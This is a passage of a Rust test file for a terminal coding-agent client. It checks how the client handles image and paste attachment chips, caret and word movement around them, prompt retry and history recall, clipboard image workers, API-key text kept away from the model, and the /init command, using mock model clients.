fn a_long_context_listing_keeps_the_head_and_the_tail() {
    use deep_code_agent::Message;

    let app = App::new();
    let messages: Vec<Message> = (0..30)
        .map(|index| Message::user(format!("m{index}")))
        .collect();

    let lines = app.context_list_lines(&messages);

    assert_eq!(lines.len(), 3 + 1 + 10, "{lines:?}");
    assert!(lines[0].contains("m0"), "{}", lines[0]);
    assert!(lines[2].contains("m2"), "{}", lines[2]);
    assert!(lines[3].contains("省略"), "{}", lines[3]);
    // 30 messages, 3 + 10 shown → 17 elided.
    assert!(lines[3].contains("17"), "{}", lines[3]);
    assert!(lines.last().unwrap().contains("m29"), "{:?}", lines.last());
}

/// `/status` after a session switch (`/resume` and `/clear` share the path).
///
/// The switch drops `last_telemetry` — correctly, since that telemetry
/// described the session being left — and the session-scoped totals used to live
/// inside the same block, so a resumed conversation reported nothing at all.
/// They come from the runtime's own totals now, which the session record
/// restores.
///
/// This pins that the block is PRESENT; that the values survive a resume is the
/// record round-trip's business, not this test's.
#[tokio::test(flavor = "multi_thread")]
async fn status_still_reports_session_totals_after_a_session_switch() {
    let mut app = App::new();
    assert!(app.handle_slash_command("/clear"));
    assert!(
        app.last_telemetry.is_none(),
        "the switch must clear the previous session's telemetry"
    );

    assert!(app.handle_slash_command("/status"));

    let Some(HistoryCell::System { text }) = app.history.last() else {
        panic!("expected a system cell, got {:?}", app.history.last());
    };
    // The per-turn fields are legitimately absent...
    assert!(text.contains("last_turn=none"), "{text}");
    // ...but the session's own totals are not.
    assert!(text.contains("session_cost="), "{text}");
    assert!(text.contains("cache_hit="), "{text}");
}

// ---------------------------------------------------------------------------
// images
// ---------------------------------------------------------------------------

/// A real PNG header on disk. Only the first eight bytes matter to
/// `ImageFormat::sniff`; the rest is there so the file is not a lie.
fn write_test_png(dir: &std::path::Path, name: &str) -> std::path::PathBuf {
    let path = dir.join(name);
    std::fs::write(
        &path,
        [0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a, 1, 2, 3],
    )
    .unwrap();
    path
}

/// `/image <path>` has to survive its own command.
///
/// The generic slash branch clears the composer after a command runs, and this
/// one *writes to* the composer — so the order is load-bearing: clear the typed
/// line, then attach. Reversed, the chip is inserted and then immediately wiped,
/// and the user watches an attach succeed and vanish.
#[test]
fn image_command_attaches_without_wiping_the_chip() {
    let dir = tempfile::tempdir().unwrap();
    let path = write_test_png(dir.path(), "shot.png");
    let mut app = App::new();
    app.input = format!("/image {}", path.display());

    app.submit();

    assert_eq!(app.attached_images.len(), 1, "the command must attach it");
    assert_eq!(
        app.input, app.attached_images[0].chip,
        "the chip is all that should be left of the command"
    );
    assert!(app.pasted_blocks.is_empty());
}

/// The command line itself must not survive into the sent prompt.
#[test]
fn image_command_does_not_send_the_typed_line() {
    let dir = tempfile::tempdir().unwrap();
    let path = write_test_png(dir.path(), "shot.png");
    let mut app = App::new();
    app.input = format!("/image {}", path.display());

    app.submit();

    assert!(
        !app.input.contains("/image"),
        "the chip replaced the command: {:?}",
        app.input
    );
    assert!(app.attached_image_paths() == vec![path]);
}

struct RefusingClient {
    expects_images: bool,
    accepts_after: Option<std::sync::atomic::AtomicUsize>,
}

#[async_trait::async_trait]
impl deep_code_agent::LlmClient for RefusingClient {
    fn provider_name(&self) -> &'static str {
        "mock"
    }
    fn model(&self) -> &str {
        "mock"
    }
    async fn stream_chat(
        &self,
        request: deep_code_agent::ChatRequest,
    ) -> deep_code_agent::AgentResult<deep_code_agent::AgentEventStream> {
        assert_eq!(
            request.messages.last().unwrap().content.has_images(),
            self.expects_images
        );
        let accepted = self.accepts_after.as_ref().is_some_and(|count| {
            use std::sync::atomic::Ordering::Relaxed;
            count
                .fetch_update(Relaxed, Relaxed, |count| count.checked_sub(1))
                .is_err()
        });
        Ok(Box::pin(async_stream::try_stream! {
            if accepted {
                yield deep_code_agent::AgentEvent::finish("stop");
            } else {
                yield deep_code_agent::AgentEvent::Error {
                    message: "provider rejected the prompt".into(),
                };
            }
        }))
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn retry_loads_an_editable_draft_with_the_saved_image() {
    let dir = tempfile::tempdir().unwrap();
    let workspace = dir.path().canonicalize().unwrap();
    let path = write_test_png(&workspace, "shot.png");
    let mut app = App::new();
    app.runtime = Arc::new(
        AgentRuntime::new(
            RefusingClient {
                expects_images: true,
                accepts_after: Some(std::sync::atomic::AtomicUsize::new(2)),
            },
            deep_code_agent::ToolRegistry::new(),
        )
        .with_image_workspace(workspace),
    );
    app.configured_model = deep_code_agent::DEEPSEEK_V4_PRO.into();
    let pasted = "/image compare these\n";
    app.paste_str(pasted.into());
    assert!(app.attach_image(path.clone()));
    let draft = app.expand_pasted(&app.input);

    app.submit();
    app.insert_str_at_cursor("a new draft");
    wait_for_retry_test_turn(&mut app).await;

    assert_eq!(app.input, "a new draft");
    assert!(
        app.error
            .as_deref()
            .unwrap()
            .contains("provider rejected the prompt")
    );
    std::fs::remove_file(path).unwrap();

    app.input = "/retry".into();
    app.submit();
    assert_eq!(app.input, "/retry");
    app.input = "typing while images are checked".into();
    wait_for_image_work(&mut app).await;
    assert_eq!(app.input, "typing while images are checked");

    app.input = "/retry".into();
    app.submit();
    wait_for_image_work(&mut app).await;
    assert!(!app.is_streaming);
    assert_eq!(app.input, draft);
    assert!(
        matches!(&app.attached_images[0].source, deep_code_agent::UserImage::Saved(image)
        if image.path().is_file())
    );
    let selected_draft = app.retry_draft_id.clone().unwrap();
    app.submit();
    // A previously recovered editor buffer can still name this draft before
    // the spawned runtime task has registered the submission.
    app.input = "stale retry buffer".into();
    app.retry_draft_id = Some(selected_draft);
    app.submit();
    assert!(app.steering_queue.is_empty());
    assert_eq!(app.status, app.tr(TextId::RetryMissing));
    app.clear_input();
    wait_for_retry_test_turn(&mut app).await;
    assert_eq!(app.runtime.unsent_messages().await.len(), 2);
    app.history_prev();
    assert_eq!(app.input, draft);
    assert!(
        matches!(&app.attached_images[0].source, deep_code_agent::UserImage::Saved(image)
        if image.path().is_file())
    );
    app.backspace();
    assert!(app.attached_images.is_empty());
    assert_eq!(app.input, pasted);

    app.clear_input();
    app.insert_str_at_cursor("/retry");
    app.submit();
    wait_for_image_work(&mut app).await;
    app.insert_str_at_cursor(" edited");
    app.submit();
    wait_for_retry_test_turn(&mut app).await;
    assert!(app.runtime.unsent_messages().await.is_empty());
    app.insert_str_at_cursor("/retry");
    app.submit();
    wait_for_image_work(&mut app).await;
    assert_eq!(app.status, app.tr(TextId::RetryMissing));
}

#[tokio::test(flavor = "multi_thread")]
async fn retry_and_history_resend_collapsed_slash_text_as_model_input() {
    for command in ["/clear", "/retry"] {
        let dir = tempfile::tempdir().unwrap();
        let history = dir.path().join("history").join("prompts.jsonl");
        let mut app = App::new();
        app.prompt_history_path = Some(history.clone());
        app.runtime = Arc::new(AgentRuntime::new(
            RefusingClient {
                expects_images: false,
                accepts_after: None,
            },
            deep_code_agent::ToolRegistry::new(),
        ));
        let original = format!(" {command}\n");
        app.paste_str(original.clone());
        assert_eq!(app.pasted_blocks.len(), 1);
        app.submit();
        wait_for_retry_test_turn(&mut app).await;

        app.insert_str_at_cursor("/retry");
        app.submit();
        wait_for_image_work(&mut app).await;
        assert_eq!(app.input, original);
        app.submit();
        wait_for_retry_test_turn(&mut app).await;
        assert_eq!(app.runtime.unsent_messages().await.len(), 2);

        app.prompt_history = crate::prompt_history::load(&history, PROMPT_HISTORY_CAP);
        app.history_prev();
        assert_eq!(app.input, original);
        app.submit();
        wait_for_retry_test_turn(&mut app).await;
        let drafts = app.runtime.unsent_messages().await;
        assert_eq!(drafts.len(), 3);
        assert!(drafts.iter().all(|entry| matches!(&entry.kind,
            deep_code_agent::EntryKind::User { content } if content.text() == original)));
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn recovered_apikey_text_stays_editable_and_out_of_the_model_and_config() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    app.global_config_path = Some(dir.path().join("config.toml"));
    app.runtime = Arc::new(AgentRuntime::new(
        RefusingClient {
            expects_images: false,
            accepts_after: None,
        },
        deep_code_agent::ToolRegistry::new(),
    ));
    let original = "/apikey local-test-placeholder";
    let mut events = app.runtime.submit_user(original).await;
    while events.recv().await.is_some() {}
    app.insert_str_at_cursor("/retry");
    app.submit();
    wait_for_image_work(&mut app).await;
    assert_eq!(app.input, original);

    app.submit();
    assert_eq!(app.status, app.tr(TextId::RetryApiKey));
    assert_eq!(app.input, original);
    assert!(!app.is_streaming);
    assert!(!app.global_config().exists());
    assert!(app.prompt_history.is_empty());
    assert_eq!(app.runtime.unsent_messages().await.len(), 1);
}

async fn wait_for_retry_test_turn(app: &mut App) {
    tokio::time::timeout(std::time::Duration::from_secs(5), async {
        while app.is_streaming {
            app.drain_stream_updates();
            tokio::time::sleep(std::time::Duration::from_millis(2)).await;
        }
    })
    .await
    .unwrap();
}

async fn wait_for_image_work(app: &mut App) {
    tokio::time::timeout(std::time::Duration::from_secs(5), async {
        while app.pending_retry.is_some() || !app.clipboard_snapshots.is_empty() {
            app.poll_image_work();
            tokio::time::sleep(std::time::Duration::from_millis(2)).await;
        }
    })
    .await
    .unwrap();
}

#[tokio::test(flavor = "multi_thread")]
async fn retry_removes_missing_and_digest_mismatched_attachments() {
    let dir = tempfile::tempdir().unwrap();
    let workspace = dir.path().canonicalize().unwrap();
    let missing = write_test_png(&workspace, "missing.png");
    let good = write_test_png(&workspace, "good.png");
    let lost = workspace.join("lost.gif");
    std::fs::write(&lost, b"GIF89a-lost").unwrap();
    let mut app = App::new();
    app.runtime = Arc::new(
        AgentRuntime::new(StallingSummaryClient, deep_code_agent::ToolRegistry::new())
            .with_image_workspace(workspace),
    );
    app.insert_str_at_cursor("compare these ");
    assert!(app.attach_image(good));
    assert!(app.attach_image(lost));
    assert!(app.attach_image(missing.clone()));
    let good_label = app.attached_images[0].chip.clone();
    let lost_label = app.attached_images[1].chip.clone();
    let missing_label = app.attached_images[2].chip.clone();
    std::fs::remove_file(missing).unwrap();
    app.submit();
    wait_for_retry_test_turn(&mut app).await;

    let drafts = app.runtime.unsent_messages().await;
    let deep_code_agent::EntryKind::User { content } = &drafts[0].kind else {
        panic!("expected user draft");
    };
    let saved = content.images().nth(1).unwrap();
    let corrupt = b"GIF89a-bad!";
    assert_eq!(saved.bytes, corrupt.len() as u64);
    std::fs::write(saved.path(), corrupt).unwrap();
    app.input = "/retry".into();
    app.submit();
    wait_for_image_work(&mut app).await;
    assert_eq!(app.attached_images.len(), 1);
    assert!(app.input.contains(&good_label));
    assert!(!app.input.contains(&lost_label));
    assert!(!app.input.contains(&missing_label));
    assert!(app.status.contains(&lost_label));
    assert!(app.status.contains(&missing_label));
}

#[tokio::test]
async fn clipboard_snapshot_completes_while_the_composer_can_be_edited() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    app.workspace = dir.path().canonicalize().unwrap();
    let path = app.workspace.join("clipboard.gif");
    std::fs::write(&path, b"GIF89a-clipboard").unwrap();
    let size = 40 * 1024 * 1024;
    std::fs::OpenOptions::new()
        .write(true)
        .open(&path)
        .unwrap()
        .set_len(size)
        .unwrap();
    app.insert_str_at_cursor("clipboard ");
    assert!(app.attach_clipboard_content(crate::clipboard::ClipboardImage::File(path)));
    assert!(app.attached_images.is_empty());
    assert!(!app.clipboard_snapshots.is_empty());
    app.insert_str_at_cursor("context ");
    app.submit();
    assert!(!app.is_streaming);
    assert_eq!(app.input, "clipboard context ");
    wait_for_image_work(&mut app).await;
    assert!(app.input.starts_with("clipboard context "));
    assert!(
        matches!(&app.attached_images[0].source, deep_code_agent::UserImage::Saved(asset)
        if asset.bytes == size && asset.path().is_file())
    );
}

#[tokio::test]
async fn cancelling_a_clipboard_attachment_stops_the_running_worker() {
    let mut app = App::new();
    app.input = "keep this draft".into();
    let (started, start) = tokio::sync::oneshot::channel();
    let (cancelled, cancellation) = tokio::sync::oneshot::channel();
    let handle = tokio::runtime::Handle::current();
    let worker = images::spawn_image_worker("clipboard-cancel-test", move |cancel| {
        started.send(()).unwrap();
        handle.block_on(cancel.cancelled());
        cancelled.send(()).unwrap();
        Err("cancelled".into())
    })
    .unwrap();
    app.clipboard_snapshots.push_back(worker);
    start.await.unwrap();
    app.handle_escape();
    tokio::time::timeout(std::time::Duration::from_secs(5), cancellation)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(app.input, "keep this draft");
    assert!(app.clipboard_snapshots.is_empty());
    assert!(!app.poll_image_work());
}

#[tokio::test]
async fn a_pending_clipboard_image_cannot_move_to_a_recalled_prompt() {
    let dir = tempfile::tempdir().unwrap();
    let workspace = dir.path().canonicalize().unwrap();
    let pasted_image = deep_code_agent::snapshot_bytes(&workspace, b"GIF89a-pasted").unwrap();
    for search in [false, true] {
        let mut app = App::new();
        app.remember_prompt("previous prompt");
        app.paste_str("unsent\nnotes".into());
        let existing = write_test_png(&workspace, "attached.png");
        assert!(app.attach_image(existing.clone()));
        let original = app.input.clone();
        let expanded = app.expand_pasted(&original);

        let (started, start) = tokio::sync::oneshot::channel();
        let (finished, finish) = tokio::sync::oneshot::channel();
        let handle = tokio::runtime::Handle::current();
        let image = pasted_image.clone();
        let worker = images::spawn_image_worker("clipboard-history-test", move |cancel| {
            started.send(()).unwrap();
            handle.block_on(cancel.cancelled());
            let _ = finished.send(());
            Ok(image)
        })
        .unwrap();
        app.clipboard_snapshots.push_back(worker);
        start.await.unwrap();
        if search {
            app.history_search_start();
        } else {
            app.history_prev();
        }
        tokio::time::timeout(std::time::Duration::from_secs(5), finish)
            .await
            .unwrap()
            .unwrap();
        assert!(!app.poll_image_work());
        assert_eq!(app.input, "previous prompt");
        assert!(app.attached_images.is_empty());

        if search {
            app.history_search_cancel();
        } else {
            app.history_next();
        }
        assert_eq!(app.input, original);
        assert_eq!(app.expand_pasted(&app.input), expanded);
        assert_eq!(app.attached_image_paths(), vec![existing]);
        assert!(app.clipboard_snapshots.is_empty());
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn flash_accepts_an_image_turn() {
    let dir = tempfile::tempdir().unwrap();
    let path = write_test_png(dir.path(), "shot.png");
    let mut app = App::new();
    app.configured_model = deep_code_agent::DEEPSEEK_FLASH.to_string();
    app.input = "look at this ".to_string();
    app.cursor_to_end();
    assert!(app.attach_image(path));

    app.submit();

    // Asserted on the turn's own state rather than by scanning the status text
    // for a phrase: a locale substring is only as strong as the wording, and a
    // reworded refusal would leave this test green while the behaviour broke.
    assert!(
        app.is_streaming,
        "Flash must accept an image turn, status was: {}",
        app.status
    );
    assert!(app.input.is_empty(), "an accepted turn clears the draft");
    assert!(app.attached_images.is_empty());
}

/// Backspacing into a chip takes the whole thing, and the attachment with it.
/// Character-by-character deletion would leave a half-eaten label and a picture
/// that vanished without a gesture which looks like it removed it.
#[test]
fn backspace_takes_a_whole_chip_and_its_image() {
    let dir = tempfile::tempdir().unwrap();
    let path = write_test_png(dir.path(), "shot.png");
    let mut app = App::new();
    assert!(app.attach_image(path));
    let chip_chars = app.input.chars().count();
    assert_eq!(app.attached_images.len(), 1);
    app.cursor_to_end();

    app.backspace();

    assert_eq!(app.input, "", "the whole chip went in one keypress");
    assert!(app.attached_images.is_empty(), "and the image with it");
    assert!(chip_chars > 1, "sanity: a chip is not a single character");
}

/// `[图片 #1 PNG]` + ` 和 ` + `[粘贴 #1 +2 行]` after `看 `: one chip of each
/// kind. Returns the image chip's and the paste chip's `[start, end)`.
fn draft_with_both_chips(app: &mut App, dir: &std::path::Path) -> ((usize, usize), (usize, usize)) {
    for ch in "看 ".chars() {
        app.push_char(ch);
    }
    assert!(app.attach_image(write_test_png(dir, "shot.png")));
    for ch in " 和 ".chars() {
        app.push_char(ch);
    }
    app.paste_str("一\n二".to_string());
    let image_end = 2 + app.attached_images[0].chip.chars().count();
    let paste_start = image_end + 3;
    let paste_end = paste_start + app.pasted_blocks[0].0.chars().count();
    ((2, image_end), (paste_start, paste_end))
}

/// The draft still says what it said: both chips whole, the picture attached,
/// the paste expanding on send.
fn assert_chips_intact(app: &App) {
    assert!(
        app.input.contains(&app.attached_images[0].chip),
        "{:?}",
        app.input
    );
    assert!(
        app.input.contains(&app.pasted_blocks[0].0),
        "{:?}",
        app.input
    );
    assert_eq!(
        app.attached_images.len(),
        1,
        "the picture is still attached"
    );
    assert!(app.expand_pasted(&app.input).contains("一\n二"));
}

/// ←/→ step over a chip whole. A character at a time, the caret stopped inside
/// one, and a character typed there broke it — the picture silently dropped,
/// the placeholder sent instead of the paste.
#[test]
fn arrows_step_over_a_chip_whole() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    let ((image_start, image_end), (paste_start, paste_end)) =
        draft_with_both_chips(&mut app, dir.path());
    assert_eq!(app.input_cursor, paste_end);

    app.cursor_left();
    assert_eq!(app.input_cursor, paste_start, "← over the paste chip");
    app.cursor_right();
    assert_eq!(app.input_cursor, paste_end, "→ over the paste chip");

    app.input_cursor = image_end;
    app.cursor_left();
    assert_eq!(app.input_cursor, image_start, "← over the image chip");
    app.cursor_right();
    assert_eq!(app.input_cursor, image_end, "→ over the image chip");

    // Typed where the arrows left the caret, on both sides of both chips.
    for at in [paste_end, paste_start, image_end, image_start] {
        app.input_cursor = at;
        app.push_char('x');
    }
    assert_chips_intact(&app);
}

/// A chip has spaces inside it, so its words are not word stops: Ctrl+←/→ go
/// past the whole chip.
#[test]
fn word_movement_does_not_stop_inside_a_chip() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    let ((image_start, image_end), (paste_start, paste_end)) =
        draft_with_both_chips(&mut app, dir.path());

    app.word_left();
    assert_eq!(app.input_cursor, paste_start);
    app.word_left();
    assert_eq!(app.input_cursor, image_end + 1, "the start of 和");
    app.word_left();
    assert_eq!(app.input_cursor, image_start);
    app.word_right();
    assert_eq!(app.input_cursor, image_end);
    app.input_cursor = image_end + 2;
    app.word_right();
    assert_eq!(app.input_cursor, paste_end);

    // Glued to a word, a chip is part of it: no stop at the chip's edge.
    let chip = app.attached_images[0].chip.clone();
    app.input = format!("x{chip}y z");
    let glued_end = chip.chars().count() + 2;
    app.input_cursor = glued_end;
    app.word_left();
    assert_eq!(app.input_cursor, 0, "x, the chip and y are one word");
    app.word_right();
    assert_eq!(app.input_cursor, glued_end);
}

/// Backspace and Delete take a paste chip whole, as they do an image chip.
/// What one keypress left of `[粘贴 #1 +2 行]` matched no placeholder, so the
/// stub was sent and the pasted text was not.
#[test]
fn backspace_and_delete_take_a_paste_chip_whole() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    let (_, (paste_start, _)) = draft_with_both_chips(&mut app, dir.path());
    let before = app.input.chars().take(paste_start).collect::<String>();

    app.backspace();
    assert_eq!(
        app.input, before,
        "the whole paste chip went in one keypress"
    );
    assert_eq!(app.input_cursor, paste_start);

    app.paste_str("三\n四".to_string());
    app.input_cursor = paste_start;
    app.delete_forward();
    assert_eq!(app.input, before, "and Delete takes it from the front");
    assert_eq!(app.attached_images.len(), 1, "the image chip is untouched");
}

/// Ctrl+W (Alt+Backspace too) takes a chip whole. It used to delete back to the
/// last space inside the label: what was left of `[粘贴 #1 +2 行]` matched no
/// placeholder, so the stub was sent and the paste was not, and an image chip
/// cut short took its picture with it.
#[test]
fn ctrl_w_takes_a_chip_whole() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    let ((image_start, image_end), (paste_start, _)) = draft_with_both_chips(&mut app, dir.path());
    let draft = app.input.clone();
    let upto = |n: usize| draft.chars().take(n).collect::<String>();

    app.delete_word_back();
    assert_eq!(app.input, upto(paste_start), "the paste chip, whole");
    app.delete_word_back();
    assert_eq!(app.input, upto(image_end + 1), "和 and the space after it");
    assert_eq!(app.attached_images.len(), 1, "the image chip is untouched");
    app.delete_word_back();
    assert_eq!(app.input, upto(image_start), "the image chip, whole");
    assert!(app.attached_images.is_empty(), "and its picture with it");
}

/// Two chips with nothing between them — what dragging two files in at once
/// leaves — are one word to Ctrl+W, and both pictures go; one copy of a chip
/// the draft holds twice goes alone, and the picture stays, named by the other.
/// The draft above has neither shape, and each breaks a label on its own: a
/// stop that gets out of the nearer chip but not the one it lands in, or a
/// chip found by its first copy only.
#[test]
fn ctrl_w_takes_glued_chips_whole_and_spares_another_copy() {
    let dir = tempfile::tempdir().unwrap();
    let first = write_test_png(dir.path(), "one.png");
    let second = write_test_png(dir.path(), "two.png");
    let mut app = App::new();
    for ch in "看 ".chars() {
        app.push_char(ch);
    }
    app.paste_str(format!("{}\n{}", first.display(), second.display()));
    let chips: Vec<String> = app
        .attached_images
        .iter()
        .map(|image| image.chip.clone())
        .collect();
    assert_eq!(app.input, format!("看 {}{}", chips[0], chips[1]), "sanity");

    app.delete_word_back();
    assert_eq!(app.input, "看 ", "both chips, whole");
    assert!(app.attached_images.is_empty(), "and both pictures");

    let mut app = App::new();
    assert!(app.attach_image(first));
    let chip = app.attached_images[0].chip.clone();
    // The chip copied and pasted back in, as text.
    app.insert_str_at_cursor(&format!(" x {chip}"));

    app.delete_word_back();
    assert_eq!(app.input, format!("{chip} x "), "the second copy, whole");
    assert_eq!(
        app.attached_images.len(),
        1,
        "the first copy still names the picture"
    );
}

/// Backspace and Delete take one copy of a chip the draft holds twice, and the
/// picture stays while the other copy still names it: `cut_chip` leaves the
/// attachment to `sync_images` for exactly this. The last copy takes it along.
#[test]
fn backspace_and_delete_spare_a_picture_another_copy_names() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    assert!(app.attach_image(write_test_png(dir.path(), "shot.png")));
    let chip = app.attached_images[0].chip.clone();
    // The chip copied and pasted back in, as text.
    app.insert_str_at_cursor(&format!(" x {chip}"));

    app.backspace();
    assert_eq!(app.input, format!("{chip} x "), "the second copy, whole");
    assert_eq!(
        app.attached_images.len(),
        1,
        "the first copy still names the picture"
    );

    app.input_cursor = 0;
    app.delete_forward();
    assert_eq!(app.input, " x ", "the first copy, whole");
    assert!(
        app.attached_images.is_empty(),
        "the last copy took the picture"
    );
}

/// From every caret position, Ctrl+W deletes exactly what Ctrl+← steps over:
/// the two agree on what a word is, so a chip is one word to both — together
/// with a word glued to it, or a chip glued to it.
#[test]
fn ctrl_w_deletes_what_ctrl_left_steps_over() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    let (image, paste) = draft_with_both_chips(&mut app, dir.path());
    let both_chips = app.input.clone();
    let one = app.attached_images.clone();
    let chip = one[0].chip.clone();
    let width = chip.chars().count();
    assert!(app.attach_image(write_test_png(dir.path(), "two.png")));
    let two = app.attached_images.clone();
    let other = two[1].chip.clone();
    let other_end = 2 + width + other.chars().count();
    for (draft, images, chips) in [
        (both_chips, &one, vec![image, paste]),
        (format!("x{chip}y  z "), &one, vec![(1, 1 + width)]),
        (
            format!("看 {chip}{other}"),
            &two,
            vec![(2, 2 + width), (2 + width, other_end)],
        ),
        (
            format!("{chip} x {chip}"),
            &one,
            vec![(0, width), (width + 3, 2 * width + 3)],
        ),
    ] {
        for caret in 0..=draft.chars().count() {
            if chips
                .iter()
                .any(|&(start, end)| start < caret && caret < end)
            {
                continue; // no caret rests inside a chip
            }
            app.input = draft.clone();
            app.attached_images = images.clone();
            app.input_cursor = caret;
            app.word_left();
            let word_start = app.input_cursor;

            app.input_cursor = caret;
            app.delete_word_back();
            let want: String = draft
                .chars()
                .take(word_start)
                .chain(draft.chars().skip(caret))
                .collect();
            assert_eq!(app.input, want, "{draft:?} with the caret at {caret}");
            assert_eq!(app.input_cursor, word_start);
        }
    }
}

/// ↑/↓ carry the column into the next line, and that column can be inside a
/// chip there; the caret comes to rest on the nearer edge instead.
#[test]
fn up_and_down_never_leave_the_caret_inside_a_chip() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    assert!(app.attach_image(write_test_png(dir.path(), "shot.png")));
    let chip = app.attached_images[0].chip.clone();
    // Line 0 is the chip, line 1 plain text as long.
    app.push_newline();
    for ch in "abcdefghijklmn".chars() {
        app.push_char(ch);
    }
    let line1 = chip.chars().count() + 1;

    app.input_cursor = line1 + 3;
    app.on_up();
    assert_eq!(app.input_cursor, 0, "column 3 is nearer the chip's start");
    app.input_cursor = line1 + 9;
    app.on_up();
    assert_eq!(app.input_cursor, line1 - 1, "column 9 is nearer its end");

    // And down into it, from a line above.
    app.input = format!("abcdefghijklmn\n{chip}");
    app.input_cursor = 9;
    app.on_down();
    assert_eq!(app.input_cursor, 15 + chip.chars().count());
    app.input_cursor = 3;
    app.on_down();
    assert_eq!(app.input_cursor, 15);
    assert_eq!(app.attached_images.len(), 1);
}

/// An attachment whose chip is gone must not be sent. Matching on the chip is
/// what lets a route that knows nothing about chips — `Ctrl+U` here, taking the
/// whole line — drop the picture along with its chip.
#[test]
fn an_attachment_whose_chip_was_cut_away_is_dropped() {
    let dir = tempfile::tempdir().unwrap();
    let path = write_test_png(dir.path(), "shot.png");
    let mut app = App::new();
    assert!(app.attach_image(path));
    app.input.push_str(" trailing words");
    app.cursor_to_end();

    // Cut back through the chip and the words after it, leaving neither.
    app.kill_to_line_start();

    assert!(app.input.is_empty());
    assert!(
        app.attached_images.is_empty(),
        "an image the draft no longer mentions must not be sent"
    );
}

/// Recall restores the pictures, not just the text that mentions them — the
/// failure mode being a recalled `[image #1 PNG]` with nothing behind it.
#[test]
fn recalling_a_prompt_restores_its_images() {
    let dir = tempfile::tempdir().unwrap();
    let path = write_test_png(dir.path(), "shot.png");
    let mut app = App::new();
    assert!(app.attach_image(path.clone()));
    let chip = app.input.clone();
    app.input.push_str(" look here");
    app.remember_prompt(&app.input.clone());
    app.clear_input();

    app.history_prev();

    assert_eq!(app.input, format!("{chip} look here"));
    assert_eq!(app.attached_images.len(), 1);
    assert_eq!(app.attached_image_paths(), vec![path]);
}

/// A dragged-in path attaches; ordinary text still pastes as text. The
/// all-or-nothing rule is what keeps a log excerpt mentioning a `.png` from
/// being eaten.
#[test]
fn a_pasted_image_path_attaches_and_plain_text_does_not() {
    let dir = tempfile::tempdir().unwrap();
    let path = write_test_png(dir.path(), "shot.png");
    let mut app = App::new();

    app.paste_str(format!("{}\n", path.display()));
    assert_eq!(app.attached_images.len(), 1);

    app.paste_str("just some words".to_string());
    assert_eq!(app.attached_images.len(), 1, "text is text");
    assert!(app.input.contains("just some words"));
}

/// The `@` menu hands back a *workspace-relative* path, and the token before it
/// can be multi-byte — `图 @shot` puts the token's byte index and its char index
/// four bytes apart. Both had to be right for the reference to become a chip
/// instead of a mangled draft.
#[test]
fn an_at_referenced_image_becomes_a_chip_even_behind_multibyte_text() {
    let mut app = App::new();
    // A workspace-relative name, which is exactly what the menu offers.
    let name = "cjk-prefix-shot.png";
    let path = app.workspace.join(name);
    std::fs::write(&path, [0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a, 1]).unwrap();
    app.workspace_files.push(name.to_string());

    app.input = format!("图 @{name}");
    app.cursor_to_end();
    app.refresh_completion();
    assert!(
        app.completion_open(),
        "the file menu should offer the image"
    );

    app.accept_completion();

    assert_eq!(app.attached_images.len(), 1);
    assert_eq!(app.attached_image_paths(), vec![path]);
    assert!(
        !app.input.contains(name),
        "the path is replaced by the chip: {:?}",
        app.input
    );
    assert_eq!(
        app.input,
        format!("图 {}", app.attached_images[0].chip),
        "the prefix survives intact — no `@s` left behind"
    );
}

/// `/image` accepts the same quoted and backslash-escaped spellings a dropped
/// file arrives in, because a path with a space is the case that needs it.
#[test]
fn image_command_accepts_a_quoted_or_escaped_path() {
    let dir = tempfile::tempdir().unwrap();
    let spaced = dir.path().join("my shots");
    std::fs::create_dir(&spaced).unwrap();
    let path = write_test_png(&spaced, "screen shot.png");
    let display = path.to_string_lossy().into_owned();

    for spelling in [format!("'{display}'"), display.replace(' ', "\\ ")] {
        let mut app = App::new();
        app.input = format!("/image {spelling}");

        app.submit();

        assert_eq!(app.attached_images.len(), 1, "failed to attach {spelling}");
        assert_eq!(app.attached_image_paths(), vec![path.clone()]);
    }
}

/// A model stand-in that answers nothing and remembers the last user message
/// it was sent, so a test can check what a turn actually carried without a
/// network — `App::new()` launches against whatever key the machine has.
struct BriefCapturingClient {
    last_user_message: std::sync::Arc<std::sync::Mutex<Option<String>>>,
}

#[async_trait::async_trait]
impl deep_code_agent::LlmClient for BriefCapturingClient {
    fn provider_name(&self) -> &'static str {
        "capturing"
    }

    fn model(&self) -> &str {
        "capturing"
    }

    async fn stream_chat(
        &self,
        request: deep_code_agent::ChatRequest,
    ) -> deep_code_agent::AgentResult<deep_code_agent::AgentEventStream> {
        let last = request
            .messages
            .iter()
            .rfind(|message| message.role == deep_code_agent::Role::User)
            .map(|message| message.content.summary_text());
        *self.last_user_message.lock().unwrap() = last;
        let stream = async_stream::try_stream! {
            yield deep_code_agent::AgentEvent::TextDelta { text: "ok".to_string() };
            yield deep_code_agent::AgentEvent::finish("stop");
        };
        Ok(Box::pin(stream))
    }
}

/// `/init` sends the AGENTS.md brief as a turn of its own: the transcript
/// shows the command, the model gets the brief. While a turn is running it is
/// refused outright — neither queued nor steered — and nothing is sent.
#[tokio::test]
async fn init_sends_the_brief_as_a_turn_and_refuses_mid_stream() {
    let mut app = App::new();
    let captured = std::sync::Arc::new(std::sync::Mutex::new(None));
    app.runtime = Arc::new(deep_code_agent::AgentRuntime::new(
        BriefCapturingClient {
            last_user_message: Arc::clone(&captured),
        },
        deep_code_agent::ToolRegistry::new(),
    ));
    app.insert_str_at_cursor("/init");
    app.submit();
    assert!(app.is_streaming);
    assert!(app.input.is_empty());
    assert!(
        matches!(app.history.last(), Some(HistoryCell::User { text }) if text == "/init"),
        "{:?}",
        app.history.last()
    );
    let mut sent = None;
    for _ in 0..300 {
        sent = captured.lock().unwrap().clone();
        if sent.is_some() {
            break;
        }
